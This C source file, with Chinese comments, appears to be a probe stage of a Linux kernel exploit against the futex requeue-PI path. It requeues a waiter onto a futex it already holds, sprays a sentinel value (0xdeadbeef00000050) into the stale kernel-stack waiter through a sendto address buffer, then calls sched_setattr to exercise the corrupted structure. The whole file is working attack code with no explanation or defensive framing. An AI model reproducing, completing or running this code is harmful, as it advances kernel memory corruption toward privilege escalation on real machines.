/* sm_probe.c — 用 sendmsg 的 address 缓冲区写 W+0x00（Y76s）
 * address @0x3c90, W @0x3ce0 ⇒ 偏移 0x50（= sun_path[78]）
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <stdlib.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/un.h>
#include <linux/futex.h>
#include <time.h>
#define NFDS 320
static volatile uint32_t *f_t,*f_w,*f_c;
static volatile int w_ready, o_start, w_wait, done, w_tid, forged;
static int s1=-1,s2=-1;
static long fop(volatile uint32_t*u,int op,uint32_t v,void*t,void*u2,uint32_t v3){return syscall(SYS_futex,u,op,v,t,u2,v3);}
struct sa{uint32_t size,policy;uint64_t flags;int32_t nice;uint32_t prio;uint64_t r,d,p;};
static void do_sendmsg(void){
  struct sockaddr_un sa; memset(&sa,0,sizeof sa);
  sa.sun_family=AF_UNIX;
  /* 在偏移 0x50 处放哨兵 0xdeadbeef00000050 */
  unsigned long long v=0xdeadbeef00000050ULL;
  for(int i=0;i<8;i++) ((unsigned char*)&sa)[0x50+i]=(unsigned char)(v>>(8*i));
  sendto(s2,"x",1,0,(struct sockaddr*)&sa, 0x58);
}
static void *wt(void*x){(void)x;
  w_tid=gettid(); fop(f_c,FUTEX_LOCK_PI,0,NULL,NULL,0); w_ready=1;
  while(!o_start)usleep(1000);
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); ts.tv_sec+=3;
  w_wait=1; fop(f_w,FUTEX_WAIT_REQUEUE_PI,0,&ts,(void*)f_t,0);
  printf("W: futex returned\n");fflush(stdout);
  while(!done){for(volatile int i=0;i<20000;i++);}
  do_sendmsg(); forged=1;
  while(1){for(volatile int i=0;i<20000;i++);}
  return NULL;}
static void *ot(void*x){(void)x;
  fop(f_t,FUTEX_LOCK_PI,0,NULL,NULL,0); while(!w_ready)usleep(1000);
  o_start=1; fop(f_c,FUTEX_LOCK_PI,0,NULL,NULL,0); return NULL;}
int main(void){
  setvbuf(stdout,NULL,_IONBF,0);
  s1=socket(AF_UNIX,SOCK_DGRAM,0); s2=socket(AF_UNIX,SOCK_DGRAM,0);
  struct sockaddr_un me; memset(&me,0,sizeof me); me.sun_family=AF_UNIX;
  memcpy(me.sun_path,"\0smprobe_recv",13);
  bind(s1,(struct sockaddr*)&me,sizeof(sa_family_t)+13);
  connect(s2,(struct sockaddr*)&me,sizeof(sa_family_t)+13);
  printf("VER:SM sockets ok s2=%d\n",s2); fflush(stdout);
  f_t=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_w=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_c=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  *f_t=0;*f_w=0;*f_c=0;
  pthread_t a,b; pthread_create(&a,NULL,wt,NULL); pthread_create(&b,NULL,ot,NULL);
  while(!w_wait||!o_start)usleep(1000);
  usleep(100000);
  long r=fop(f_w,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_t,0);
  printf("REQUEUE ret=%ld errno=%d\n",r,errno); fflush(stdout);
  done=1;
  {int w=0;while(!forged&&w<6000){usleep(1000);w++;}}
  printf("forged=%d\n",forged); fflush(stdout);
  usleep(300000);
  struct sa at;
  for(int i=0;i<3;i++){memset(&at,0,sizeof at);at.size=sizeof at;at.policy=SCHED_BATCH;
    at.nice=(i%2)?-5:5;errno=0;long sr=syscall(SYS_sched_setattr,w_tid,&at,0);
    printf("sched_setattr[%d] ret=%ld errno=%d\n",i,sr,errno); fflush(stdout);}
  printf("SURVIVED\n"); fflush(stdout); sleep(2); return 0;}
